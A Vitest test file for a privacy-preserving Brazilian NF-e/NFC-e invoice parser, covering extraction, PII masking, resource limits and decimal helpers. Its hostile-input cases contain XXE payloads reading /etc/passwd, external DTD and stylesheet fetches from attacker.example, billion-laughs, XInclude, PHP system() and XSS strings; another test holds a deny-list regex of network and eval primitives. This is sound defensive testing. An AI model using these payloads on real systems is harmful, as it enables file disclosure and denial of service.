import { readdirSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import type { DomDocumentLike, DomNodeLike, DomParserLike } from "../dom-adapter";
import { draftOracleFacts, parseNfeBytes, parseNfeXml, readNfeFile, DEFAULT_LIMITS, CNPJ_MASK, CPF_MASK } from "../index";
import { resolveLimits } from "../limits";
import { maskAccessKey, scrubFreeText } from "../mask";
import { fromCentavos, percentToFraction, sumCentavos, toCentavos } from "../money";
import type { NfeErrorCode, NfeParseResult, XNode } from "../types";
import { decodeEntities, scanXml } from "../xml-scan";

const here = dirname(fileURLToPath(import.meta.url));
const moduleDir = join(here, "..");
const fixture = (name: string) => readFileSync(join(moduleDir, "fixtures", name), "utf8");
const NFE55 = fixture("nfe55-procnfe-synthetic.xml");
const NFCE65 = fixture("nfce65-cpf-synthetic.xml");

/** Every identifier, name and contact detail present in the fixtures. None may survive parsing. */
const PII = [
  "99000123000190",
  "99000456000119",
  "99000789000148",
  "11144477735",
  "99.000.456/0001-19",
  "111.444.777-35",
  "MOVEIS FICTICIOS",
  "COMPRADORA IMAGINARIA",
  "MERCADINHO DE MENTIRA",
  "FULANO",
  "RUA INVENTADA",
  "AVENIDA FICTICIA",
  "111222333444",
  "555666777888",
  "999888777666",
  "@",
  "1130000000",
  "000001234",
  "12345678",
  "135260000000001",
  "U1lOVEhFVElD",
];

function expectOk(r: NfeParseResult) {
  if (!r.ok) throw new Error(`expected ok, got ${r.error.code}`);
  return r;
}
function code(r: NfeParseResult): NfeErrorCode | "OK" {
  return r.ok ? "OK" : r.error.code;
}
const wrap = (inner: string, prolog = "") => `<?xml version="1.0" encoding="UTF-8"?>${prolog}${inner}`;
const MINI = (extra = "") =>
  `<NFe xmlns="http://www.portalfiscal.inf.br/nfe"><infNFe versao="4.00"><ide><mod>55</mod></ide>${extra}<det nItem="1"><prod><xProd>X</xProd><vProd>1.00</vProd></prod></det></infNFe></NFe>`;

describe("extraction — NF-e 55 (procNFe)", () => {
  const r = expectOk(parseNfeXml(NFE55));
  const s = r.summary;

  it("runs on the scanner alone when no DOMParser exists (Node)", () => {
    expect(r.engine).toBe("scanner");
  });

  it("extracts header fields and reduces dhEmi to a date", () => {
    expect(s.model).toBe("55");
    expect(s.layoutVersion).toBe("4.00");
    expect(s.emissionDate).toBe("2026-06-15");
    expect(s.natOp).toBe("VENDA DE PRODUCAO DO ESTABELECIMENTO");
    expect([s.tpNF, s.idDest, s.finNFe, s.indFinal, s.tpAmb]).toEqual(["1", "1", "1", "0", "2"]);
    expect(s.protocolStatus).toBe("100");
  });

  it("masks both parties and the access key", () => {
    expect(s.emit).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: "SP", crt: "3" });
    expect(s.dest).toEqual({ idKind: "CNPJ", idMasked: CNPJ_MASK, uf: "SP", indIEDest: "1" });
    expect(s.accessKeyMasked).toBe(`35 2606 ${"*".repeat(14)} 55 ${"*".repeat(22)}`);
  });

  it("extracts items with declared taxes as exact strings", () => {
    expect(s.items).toHaveLength(2);
    const [a, b] = s.items;
    expect(a.nItem).toBe(1);
    expect(a.ncm).toBe("94036000");
    expect(a.cfop).toBe("5101");
    expect(a.vProd).toBe("60000.00");
    expect(a.icms).toMatchObject({ group: "ICMS00", orig: "0", cst: "00", vBC: "60000.00", pICMS: "18.00", vICMS: "10800.00" });
    expect(a.ipi).toEqual({ cst: "50", vBC: "60000.00", pIPI: "9.75", vIPI: "5850.00" });
    expect(a.pis).toEqual({ cst: "01", vBC: "49200.00", pAliq: "1.65", vTrib: "811.80" });
    expect(a.cofins).toEqual({ cst: "01", vBC: "49200.00", pAliq: "7.60", vTrib: "3739.20" });
    expect(a.ibscbs).toMatchObject({ cst: "000", cClassTrib: "000001", vBC: "44649.00", pIBSUF: "0.1000", vIBSUF: "44.65", pCBS: "0.9000", vCBS: "401.84", vIBS: "44.65" });
    expect(a.issqn).toBeNull();
    expect(b.xProd).toBe("CADEIRA ESTOFADA");
    expect(b.vProd).toBe("40000.00");
  });

  it("decodes predefined entities and scrubs identifiers out of free text", () => {
    expect(s.items[0].xProd).toBe(`MESA DE JANTAR & BANCO - PEDIDO CNPJ ${CNPJ_MASK}`);
  });

  it("extracts totals", () => {
    expect(s.totals).toMatchObject({ vProd: "100000.00", vICMS: "18000.00", vIPI: "9750.00", vPIS: "1353.00", vCOFINS: "6232.00", vNF: "109750.00", vDesc: "0.00" });
    expect(s.totals.ibscbs).toEqual({ vBC: "74415.00", vIBS: "74.42", vCBS: "669.73" });
  });

  it("flags what it cannot vouch for", () => {
    expect(s.signaturePresent).toBe(true);
    expect(s.signatureVerified).toBe(false);
    const codes = r.warnings.map((w) => w.code).sort();
    expect(codes).toEqual(["HOMOLOGATION", "SIGNATURE_NOT_VERIFIED"]);
  });

  it("keeps no PII, raw XML or signature material anywhere in the result", () => {
    const json = JSON.stringify(r);
    for (const needle of PII) expect(json, needle).not.toContain(needle);
    expect(json).not.toContain("<");
    expect(json).not.toContain("infCpl");
    expect(json).not.toContain("Dados sinteticos");
  });
});

describe("extraction — NFC-e 65 with CPF", () => {
  const r = expectOk(parseNfeXml(NFCE65));
  it("masks the CPF and scrubs it from xProd", () => {
    expect(r.summary.model).toBe("65");
    expect(r.summary.dest).toEqual({ idKind: "CPF", idMasked: CPF_MASK, uf: null, indIEDest: "9" });
    expect(r.summary.emit.crt).toBe("1");
    expect(r.summary.items[0].xProd).toBe("REFRIGERANTE 2L - CLIENTE [número omitido]");
    expect(r.summary.items[0].icms).toMatchObject({ group: "ICMSSN102", csosn: "102", cst: null, pICMS: null });
    expect(r.summary.accessKeyMasked).toBe(`35 2606 ${"*".repeat(14)} 65 ${"*".repeat(22)}`);
    const json = JSON.stringify(r);
    for (const needle of PII) expect(json, needle).not.toContain(needle);
  });
  it("warns about the missing protocol and homologation; no signature warning", () => {
    expect(r.warnings.map((w) => w.code).sort()).toEqual(["HOMOLOGATION", "NO_PROTOCOL"]);
    expect(r.summary.signaturePresent).toBe(false);
  });
});

describe("hostile XML is rejected", () => {
  const cases: [string, string, NfeErrorCode][] = [
    ["classic XXE (SYSTEM entity)", wrap(MINI(), `<!DOCTYPE NFe [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`).replace("<xProd>X", "<xProd>&xxe;"), "FORBIDDEN_DTD"],
    ["external DTD", wrap(MINI(), `<!DOCTYPE NFe SYSTEM "http://attacker.example/evil.dtd">`), "FORBIDDEN_DTD"],
    ["parameter entity", wrap(MINI(), `<!DOCTYPE NFe [<!ENTITY % p SYSTEM "http://attacker.example/p.dtd"> %p;]>`), "FORBIDDEN_DTD"],
    [
      "billion laughs",
      wrap(MINI(), `<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;">]>`),
      "FORBIDDEN_DTD",
    ],
    ["lower-case doctype", wrap(MINI(), `<!doctype NFe>`), "FORBIDDEN_DTD"],
    ["doctype with odd spacing", wrap(MINI(), `<! DOCTYPE NFe>`), "FORBIDDEN_DTD"],
    ["doctype without XML declaration", `<!DOCTYPE NFe>${MINI()}`, "FORBIDDEN_DTD"],
    ["doctype hidden in a comment", wrap(MINI(), `<!-- <!DOCTYPE x [<!ENTITY a "b">]> -->`), "FORBIDDEN_DTD"],
    ["doctype hidden in CDATA", wrap(MINI(`<x><![CDATA[<!ENTITY a "b">]]></x>`)), "FORBIDDEN_DTD"],
    ["other markup declaration", wrap(MINI(), `<!FOO bar>`), "FORBIDDEN_DTD"],
    ["undeclared general entity", wrap(MINI()).replace("<xProd>X", "<xProd>&xxe;"), "FORBIDDEN_ENTITY"],
    ["entity in attribute", wrap(MINI()).replace('nItem="1"', 'nItem="&x;"'), "FORBIDDEN_ENTITY"],
    ["bare ampersand", wrap(MINI()).replace("<xProd>X", "<xProd>A & B"), "FORBIDDEN_ENTITY"],
    ["HTML entity", wrap(MINI()).replace("<xProd>X", "<xProd>&nbsp;"), "FORBIDDEN_ENTITY"],
    ["char ref to NUL", wrap(MINI()).replace("<xProd>X", "<xProd>&#0;"), "FORBIDDEN_CHAR"],
    ["char ref beyond Unicode", wrap(MINI()).replace("<xProd>X", "<xProd>&#x110000;"), "FORBIDDEN_CHAR"],
    ["raw control character", wrap(MINI()).replace("<xProd>X", "<xProd>\u0001"), "FORBIDDEN_CHAR"],
    ["xml-stylesheet PI", wrap(MINI(), `<?xml-stylesheet type="text/xsl" href="http://attacker.example/x.xsl"?>`), "FORBIDDEN_PI"],
    ["PI inside element", wrap(MINI(`<?php system("id"); ?>`)), "FORBIDDEN_PI"],
    ["second XML declaration", wrap(wrap(MINI())), "FORBIDDEN_PI"],
    ["UTF-16 declaration", `<?xml version="1.0" encoding="UTF-16"?>${MINI()}`, "FORBIDDEN_ENCODING"],
    ["ISO-8859-1 declaration", `<?xml version="1.0" encoding="ISO-8859-1"?>${MINI()}`, "FORBIDDEN_ENCODING"],
    ["XInclude", wrap(MINI(`<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/>`)), "FORBIDDEN_XINCLUDE"],
    ["mismatched tags", wrap("<NFe><infNFe></NFe></infNFe>"), "MALFORMED"],
    ["unclosed root", wrap("<NFe><infNFe>"), "MALFORMED"],
    ["two roots", wrap(`${MINI()}${MINI()}`), "MALFORMED"],
    ["text after root", wrap(`${MINI()}trailing`), "MALFORMED"],
    ["text before root", wrap(`junk${MINI()}`), "MALFORMED"],
    ["duplicate attribute", wrap(MINI()).replace('nItem="1"', 'nItem="1" nItem="2"'), "MALFORMED"],
    ["unquoted attribute", wrap(MINI()).replace('nItem="1"', "nItem=1"), "MALFORMED"],
    ["'<' in attribute", wrap(MINI()).replace('nItem="1"', 'nItem="<"'), "MALFORMED"],
    ["unterminated comment", wrap(`${MINI()}<!-- x`), "MALFORMED"],
    ["unterminated CDATA", wrap(MINI("<x><![CDATA[abc</x>")), "MALFORMED"],
    ["malformed XML declaration", `<?xml version="1.0" foo="bar"?>${MINI()}`, "MALFORMED"],
    ["empty", "", "EMPTY"],
    ["whitespace only", " \n\t ", "EMPTY"],
    ["not XML at all", "MZ this is not xml", "MALFORMED"],
    ["JSON", `{"a":1}`, "MALFORMED"],
    ["HTML", "<html><body><script>alert(1)</script></body></html>", "NOT_NFE"],
    ["SVG with script", `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`, "NOT_NFE"],
    ["NFS-e-like root", wrap("<CompNfse><Nfse/></CompNfse>"), "NOT_NFE"],
    ["NFe without infNFe", wrap(`<NFe xmlns="http://www.portalfiscal.inf.br/nfe"/>`), "NOT_NFE"],
    ["NFe without items", wrap(`<NFe xmlns="http://www.portalfiscal.inf.br/nfe"><infNFe><ide><mod>55</mod></ide></infNFe></NFe>`), "NOT_NFE"],
    ["CT-e model 57", wrap(MINI()).replace("<mod>55", "<mod>57"), "UNSUPPORTED_MODEL"],
    ["batch with two notes", wrap(`<enviNFe xmlns="http://www.portalfiscal.inf.br/nfe">${MINI()}${MINI()}</enviNFe>`), "MULTIPLE_NFE"],
  ];
  it.each(cases)("%s", (_name, xml, expected) => {
    const r = parseNfeXml(xml);
    expect(code(r)).toBe(expected);
    if (!r.ok) {
      // Error text is a constant per code: nothing from the document can leak through it.
      expect(r.error.message).not.toMatch(/attacker|passwd|lol|<|&/);
      expect(Object.keys(r)).toEqual(["ok", "error"]);
    }
  });

  it("never throws on arbitrary input", () => {
    const junk = ["<", "<<", "</", "<a", "<a ", "<a b", "<a b=", '<a b="', "<a/><", "&", "<a>&#;</a>", "<a>&#x;</a>", "<!", "<?", "<![CDATA[", "\uFEFF", "<a:b:c/>", "<1a/>"];
    for (const j of junk) expect(parseNfeXml(j).ok, j).toBe(false);
    // @ts-expect-error deliberate misuse
    expect(parseNfeXml(null).ok).toBe(false);
    // @ts-expect-error deliberate misuse
    expect(parseNfeXml({ length: 3 }).ok).toBe(false);
  });
});

describe("resource limits", () => {
  it("rejects documents over the byte limit, counting UTF-8 bytes", () => {
    const big = wrap(MINI(`<x>${"a".repeat(DEFAULT_LIMITS.maxBytes)}</x>`));
    expect(code(parseNfeXml(big))).toBe("TOO_LARGE");
    // 400 two-byte characters: under 1000 UTF-16 units, over 1000 UTF-8 bytes together with the envelope.
    const multi = wrap(MINI(`<x>${"é".repeat(400)}</x>`));
    expect(multi.length).toBeLessThan(1000);
    expect(code(parseNfeXml(multi, { limits: { maxBytes: 1000 } }))).toBe("TOO_LARGE");
    expect(code(parseNfeXml(multi, { limits: { maxBytes: 2000 } }))).toBe("OK");
  });

  it("rejects nesting bombs", () => {
    const depth = DEFAULT_LIMITS.maxDepth + 1;
    expect(code(parseNfeXml(wrap("<a>".repeat(depth) + "</a>".repeat(depth))))).toBe("LIMIT_DEPTH");
    expect(code(parseNfeXml(wrap("<a>".repeat(100_000) + "</a>".repeat(100_000))))).toBe("LIMIT_DEPTH");
  });

  it("rejects element floods", () => {
    expect(code(parseNfeXml(wrap(`<NFe>${"<a/>".repeat(DEFAULT_LIMITS.maxNodes)}</NFe>`)))).toBe("LIMIT_NODES");
  });

  it("rejects attribute floods", () => {
    const attrs = Array.from({ length: DEFAULT_LIMITS.maxAttrsPerElement + 1 }, (_, k) => `a${k}="1"`).join(" ");
    expect(code(parseNfeXml(wrap(`<NFe ${attrs}/>`)))).toBe("LIMIT_ATTRS");
  });

  it("rejects more than 990 items", () => {
    const det = `<det nItem="1"><prod><vProd>1.00</vProd></prod></det>`;
    const xml = wrap(`<NFe xmlns="http://www.portalfiscal.inf.br/nfe"><infNFe><ide><mod>55</mod></ide>${det.repeat(991)}</infNFe></NFe>`);
    expect(code(parseNfeXml(xml))).toBe("LIMIT_ITEMS");
    expect(code(parseNfeXml(xml.replace(det, "")))).toBe("OK");
  });

  it("truncates oversized text instead of storing it", () => {
    const r = expectOk(parseNfeXml(wrap(MINI()).replace("<xProd>X", `<xProd>${"Z".repeat(100_000)}`)));
    expect(r.summary.items[0].xProd!.length).toBeLessThanOrEqual(120);
    expect(JSON.stringify(r).length).toBeLessThan(5000);
  });

  it("lets callers tighten but never loosen limits", () => {
    const l = resolveLimits({ maxBytes: 10 ** 12, maxDepth: 5, maxItems: -1, maxNodes: Number.NaN });
    expect(l.maxBytes).toBe(DEFAULT_LIMITS.maxBytes);
    expect(l.maxDepth).toBe(5);
    expect(l.maxItems).toBe(DEFAULT_LIMITS.maxItems);
    expect(l.maxNodes).toBe(DEFAULT_LIMITS.maxNodes);
  });

  it("parses a 990-item document quickly (linear scan)", () => {
    const one = /<det nItem="1">[\s\S]*?<\/det>/.exec(NFE55)![0];
    const xml = NFE55.replace(/<det nItem="2">[\s\S]*?<\/det>/, "").replace(one, one.repeat(990));
    const t0 = performance.now();
    const r = expectOk(parseNfeXml(xml));
    const ms = performance.now() - t0;
    expect(r.summary.items).toHaveLength(990);
    expect(ms).toBeLessThan(2000);
  });
});

describe("field validation", () => {
  it("drops out-of-format values and reports the field path, never the value", () => {
    const xml = NFE55.replace("<pICMS>18.00</pICMS>", "<pICMS>18,00</pICMS>").replace("<NCM>94036000</NCM>", "<NCM>javascript:alert(1)</NCM>");
    const r = expectOk(parseNfeXml(xml));
    expect(r.summary.items[0].icms!.pICMS).toBeNull();
    expect(r.summary.items[0].ncm).toBeNull();
    const invalid = r.warnings.filter((w) => w.code === "FIELD_INVALID");
    expect(invalid.map((w) => w.field).sort()).toEqual(["det[1].ICMS.pICMS", "det[1].NCM"]);
    expect(JSON.stringify(r)).not.toContain("javascript");
    expect(JSON.stringify(r)).not.toContain("18,00");
  });

  it("rejects negative, exponent and non-ASCII-digit numbers", () => {
    for (const bad of ["-1.00", "1e5", "١٢٣", "1.", ".5", "0x10", " 1.00 x", "1.00000000000"]) {
      const r = expectOk(parseNfeXml(NFE55.replace("<vNF>109750.00</vNF>", `<vNF>${bad}</vNF>`)));
      expect(r.summary.totals.vNF, bad).toBeNull();
    }
  });

  it("does not read a value from an element that has child elements", () => {
    const r = expectOk(parseNfeXml(NFE55.replace("<vNF>109750.00</vNF>", "<vNF>1.00<x/></vNF>")));
    expect(r.summary.totals.vNF).toBeNull();
  });

  it("warns when declared items and total disagree", () => {
    const r = expectOk(parseNfeXml(NFE55.replace("<vProd>100000.00</vProd>", "<vProd>100000.01</vProd>")));
    const w = r.warnings.find((x) => x.code === "TOTAL_MISMATCH");
    expect(w && w.message).toContain("100000.00");
    expect(w && w.message).toContain("100000.01");
  });

  it("flags a non-authorised protocol status", () => {
    const r = expectOk(parseNfeXml(NFE55.replace("<cStat>100</cStat>", "<cStat>110</cStat>")));
    expect(r.warnings.some((w) => w.code === "NOT_AUTHORIZED_STATUS")).toBe(true);
  });

  it("accepts BOM, CRLF, comments, CDATA, numeric references and prefixed names", () => {
    const xml =
      "\uFEFF" +
      wrap(
        `<!-- c -->\r\n<n:NFe xmlns:n="http://www.portalfiscal.inf.br/nfe"><n:infNFe versao='4.00'><n:ide><n:mod>55</n:mod><n:natOp><![CDATA[A < B]]> &#38; &#x43;</n:natOp></n:ide>\r\n<n:det nItem="1"><n:prod><n:vProd>1.00</n:vProd></n:prod></n:det></n:infNFe></n:NFe>\r\n<!-- end -->`,
      );
    const r = expectOk(parseNfeXml(xml));
    expect(r.summary.natOp).toBe("A < B & C");
  });
});

describe("DOMParser cross-check", () => {
  /** Fake DOM built from the scanner tree, to exercise the adapter without a browser. */
  function toDom(node: XNode): DomNodeLike {
    const kids: DomNodeLike[] = [];
    if (node.text) kids.push({ nodeType: 3, nodeName: "#text", nodeValue: node.text, childNodes: [] });
    kids.push({ nodeType: 8, nodeName: "#comment", nodeValue: "ignored", childNodes: [] });
    for (const c of node.children) kids.push(toDom(c));
    return {
      nodeType: 1,
      nodeName: `ns:${node.name}`,
      localName: node.name,
      namespaceURI: node.ns,
      childNodes: kids,
      attributes: [{ name: "xmlns", value: "urn:x" }, ...Object.keys(node.attrs).map((k) => ({ name: k, value: node.attrs[k] }))],
    };
  }
  function fakeParser(mutate?: (root: XNode) => void, extra: Partial<DomDocumentLike> = {}): DomParserLike {
    return {
      parseFromString(text) {
        const root = scanXml(text, resolveLimits());
        if (mutate) mutate(root);
        const el = toDom(root);
        return { doctype: null, documentElement: el, childNodes: [el], getElementsByTagName: () => [], ...extra };
      },
    };
  }

  it("agrees with the scanner and reports the engine", () => {
    const r = expectOk(parseNfeXml(NFE55, { crossCheck: fakeParser() }));
    expect(r.engine).toBe("scanner+dom");
    expect(r.summary).toEqual(expectOk(parseNfeXml(NFE55, { crossCheck: "scanner" })).summary);
  });

  it("rejects when the two parsers extract different values", () => {
    const tamper = (root: XNode) => {
      const visit = (n: XNode) => {
        if (n.name === "vNF") n.text = "1.00";
        n.children.forEach(visit);
      };
      visit(root);
    };
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeParser(tamper) }))).toBe("PARSER_DISAGREEMENT");
  });

  it("maps DOM-level failures to rejections", () => {
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeParser(undefined, { getElementsByTagName: () => [{}] }) }))).toBe("MALFORMED");
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeParser(undefined, { doctype: {} }) }))).toBe("FORBIDDEN_DTD");
    const throwing: DomParserLike = {
      parseFromString() {
        throw new Error("<secret>document text</secret>");
      },
    };
    const r = parseNfeXml(NFE55, { crossCheck: throwing });
    expect(code(r)).toBe("MALFORMED");
    expect(JSON.stringify(r)).not.toContain("secret");
  });
});

describe("bytes and files", () => {
  const enc = new TextEncoder();
  it("parses UTF-8 bytes and rejects other encodings", () => {
    expect(code(parseNfeBytes(enc.encode(NFE55)))).toBe("OK");
    expect(code(parseNfeBytes(new Uint8Array([0xff, 0xfe, 0x3c, 0x00])))).toBe("FORBIDDEN_ENCODING");
    expect(code(parseNfeBytes(new Uint8Array([0xfe, 0xff, 0x00, 0x3c])))).toBe("FORBIDDEN_ENCODING");
    expect(code(parseNfeBytes(new Uint8Array([0x3c, 0x00, 0x61, 0x00])))).toBe("FORBIDDEN_ENCODING");
    const latin1 = Uint8Array.from([...enc.encode("<NFe><x>"), 0xe9, ...enc.encode("</x></NFe>")]);
    expect(code(parseNfeBytes(latin1))).toBe("FORBIDDEN_ENCODING");
    expect(code(parseNfeBytes(new Uint8Array(0)))).toBe("EMPTY");
  });

  it("checks size and type before reading the file", async () => {
    let reads = 0;
    const file = (over: Partial<{ size: number; name: string; type: string }>, body = NFE55) => ({
      size: enc.encode(body).byteLength,
      name: "nota.xml",
      type: "text/xml",
      arrayBuffer: async () => {
        reads++;
        return enc.encode(body).buffer as ArrayBuffer;
      },
      ...over,
    });
    expect(code(await readNfeFile(file({ size: DEFAULT_LIMITS.maxBytes + 1 })))).toBe("TOO_LARGE");
    expect(code(await readNfeFile(file({ name: "nota.pdf" })))).toBe("FILE_TYPE");
    expect(code(await readNfeFile(file({ type: "image/svg+xml" })))).toBe("FILE_TYPE");
    expect(code(await readNfeFile(file({ size: 0 })))).toBe("EMPTY");
    expect(reads).toBe(0);
    expect(code(await readNfeFile(file({})))).toBe("OK");
    expect(code(await readNfeFile(file({ type: "application/xml; charset=utf-8", name: "NOTA.XML" })))).toBe("OK");
    expect(reads).toBe(2);
    // A lying `size` does not bypass the limit: bytes are re-measured after reading.
    expect(code(await readNfeFile(file({ size: 10 }), { limits: { maxBytes: 100 } }))).toBe("TOO_LARGE");
    const failing = { size: 10, name: "a.xml", arrayBuffer: async () => Promise.reject(new Error("boom")) };
    expect(code(await readNfeFile(failing))).toBe("READ_FAILED");
    if (typeof Blob !== "undefined") expect(code(await readNfeFile(new Blob([NFCE65], { type: "text/xml" })))).toBe("OK");
  });
});

describe("masking and decimal helpers", () => {
  it("masks access keys, including alphanumeric CNPJ, and refuses anything else", () => {
    expect(maskAccessKey("NFe35260699000123000190550010000012341123456780")).not.toContain("99000123000190");
    expect(maskAccessKey("352606AB12CD34EF0190550010000012341123456780")).toBe(`35 2606 ${"*".repeat(14)} 55 ${"*".repeat(22)}`);
    expect(maskAccessKey("NFe123")).toBeNull();
    expect(maskAccessKey(null)).toBeNull();
  });

  it("scrubs identifiers in free text", () => {
    expect(scrubFreeText("CPF 111.444.777-35 ok")).toBe(`CPF ${CPF_MASK} ok`);
    expect(scrubFreeText("cnpj 99000123000190")).toBe("cnpj [número omitido]");
    expect(scrubFreeText("cnpj 99.000.123/0001-90")).toBe(`cnpj ${CNPJ_MASK}`);
    expect(scrubFreeText("novo AB12CD34EF0190 fim")).toBe(`novo ${CNPJ_MASK} fim`);
    expect(scrubFreeText("fone 11 99999-0000 x")).toBe("fone [número omitido] x");
    expect(scrubFreeText("mail a.b@c.example aqui")).toBe("mail [e-mail omitido] aqui");
    expect(scrubFreeText("PARAFUSO 10X50 NCM 7318")).toBe("PARAFUSO 10X50 NCM 7318");
    expect(scrubFreeText("  \n ")).toBeNull();
    expect(scrubFreeText("x".repeat(500))!.length).toBe(120);
  });

  it("does exact centavo arithmetic", () => {
    expect(toCentavos("0.10")! + toCentavos("0.20")!).toBe(BigInt(30));
    expect(fromCentavos(sumCentavos(["0.10", "0.20", "9999999999999.99"])!)).toBe("10000000000000.29");
    expect(fromCentavos(BigInt(-5))).toBe("-0.05");
    expect(toCentavos("1.005")).toBeNull();
    expect(sumCentavos(["1.00", null])).toBeNull();
  });

  it("shifts percentages exactly", () => {
    const cases: [string, string][] = [
      ["18.00", "0.18"],
      ["9.75", "0.0975"],
      ["1.65", "0.0165"],
      ["0.65", "0.0065"],
      ["7.6", "0.076"],
      ["100", "1.00"],
      ["0", "0.00"],
      ["0.1000", "0.001"],
      ["12.5", "0.125"],
      ["250.00", "2.50"],
    ];
    for (const [pct, frac] of cases) expect(percentToFraction(pct), pct).toBe(frac);
    expect(percentToFraction("18,00")).toBeNull();
    expect(percentToFraction(null)).toBeNull();
  });

  it("decodes only predefined and numeric references", () => {
    expect(decodeEntities("a &lt;&gt;&amp;&quot;&apos; &#65;&#x42;")).toBe(`a <>&"' AB`);
    expect(() => decodeEntities("&constructor;")).toThrow();
    expect(() => decodeEntities("&__proto__;")).toThrow();
  });
});

describe("engine facts draft", () => {
  it("pre-fills from declared values and leaves legal classification to a person", () => {
    const d = draftOracleFacts(expectOk(parseNfeXml(NFE55)).summary);
    expect(d.status).toBe("draft_requires_human_confirmation");
    expect(d.facts).toEqual({
      operation_kind: "goods",
      net_price_ex_tax_brl: "74415.00",
      regime: "lucro_real",
      legacy_icms_or_iss_rate: "0.18",
      legacy_ipi_rate: "0.0975",
      is_export: false,
      lc214_reduction_pct: null,
      selective_tax_category: null,
    });
    expect(d.unresolved).toEqual(["lc214_reduction_pct", "selective_tax_category"]);
    expect(Object.keys(d.basis).sort()).toEqual(Object.keys(d.facts).sort());
  });

  it("does not guess for Simples Nacional or heterogeneous rates", () => {
    const d = draftOracleFacts(expectOk(parseNfeXml(NFCE65)).summary);
    expect(d.facts.regime).toBeNull();
    expect(d.facts.legacy_icms_or_iss_rate).toBeNull();
    expect(d.facts.legacy_ipi_rate).toBe("0.00");
    expect(d.unresolved).toContain("regime");

    const mixed = NFE55.replace("<pICMS>18.00</pICMS>", "<pICMS>12.00</pICMS>");
    expect(draftOracleFacts(expectOk(parseNfeXml(mixed)).summary).facts.legacy_icms_or_iss_rate).toBeNull();
  });
});

describe("module hygiene", () => {
  const sources = readdirSync(moduleDir)
    .filter((f) => /\.tsx?$/.test(f))
    .map((f) => [f, readFileSync(join(moduleDir, f), "utf8")] as const);

  it("contains no network, storage, logging or dynamic-code primitive", () => {
    expect(sources.length).toBeGreaterThanOrEqual(9);
    const banned = /\b(fetch|XMLHttpRequest|sendBeacon|WebSocket|EventSource|localStorage|sessionStorage|indexedDB|postMessage|console|eval|innerHTML|dangerouslySetInnerHTML|document\.cookie)\b|new Function|import\(/;
    for (const [name, src] of sources) expect(banned.test(src), name).toBe(false);
  });

  it("imports nothing outside the module except React", () => {
    for (const [name, src] of sources) {
      const specs = [...src.matchAll(/from\s+"([^"]+)"/g)].map((m) => m[1]);
      for (const spec of specs) expect(spec === "react" || /^\.\/[a-z-]+$/.test(spec), `${name}: ${spec}`).toBe(true);
    }
  });
});
